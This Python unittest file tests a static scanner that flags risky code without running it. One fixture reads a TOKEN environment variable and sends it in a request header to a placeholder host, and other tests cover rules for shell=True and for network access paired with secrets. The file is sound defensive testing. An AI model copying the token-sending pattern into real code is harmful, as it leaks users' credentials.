import pathlib,tempfile,unittest
from scan_python import inspect

class ScanTests(unittest.TestCase):
    def setUp(self):
        self.tmp=tempfile.TemporaryDirectory()
        self.root=pathlib.Path(self.tmp.name)
    def tearDown(self):self.tmp.cleanup()
    def check(self,text):
        p=self.root/"target.py";p.write_text(text);return inspect(p)
    def rules(self,text):return {x["rule"] for x in self.check(text)["signals"]}
    def test_alias_network_and_env(self):
        r=self.check("import requests as rq\nfrom os import getenv as g\nrq.get('https://example.invalid', headers={'x':g('TOKEN')})\n")
        self.assertTrue(r["cooccurrence_network_and_sensitive_access"])
    def test_shell_true(self):
        self.assertIn("shell_true",self.rules("from subprocess import run\nrun('fixture',shell=True)"))
    def test_syntax(self):self.assertEqual("FAILED",self.check("x=(\n")["parse_status"])
    def test_no_execution(self):
        self.check("from pathlib import Path\nPath('must-not-exist').touch()\nraise RuntimeError()")
        self.assertFalse((self.root/"must-not-exist").exists())
        self.assertFalse(pathlib.Path("must-not-exist").exists())
    def test_benign(self):self.assertEqual(set(),self.rules("def f(x):\n    return x+1\n"))
    def test_symlink(self):
        p=self.root/"target.py";p.write_text("pass");symlink=self.root/"link.py";symlink.symlink_to(p)
        with self.assertRaises(ValueError):inspect(symlink)
if __name__=="__main__":unittest.main()
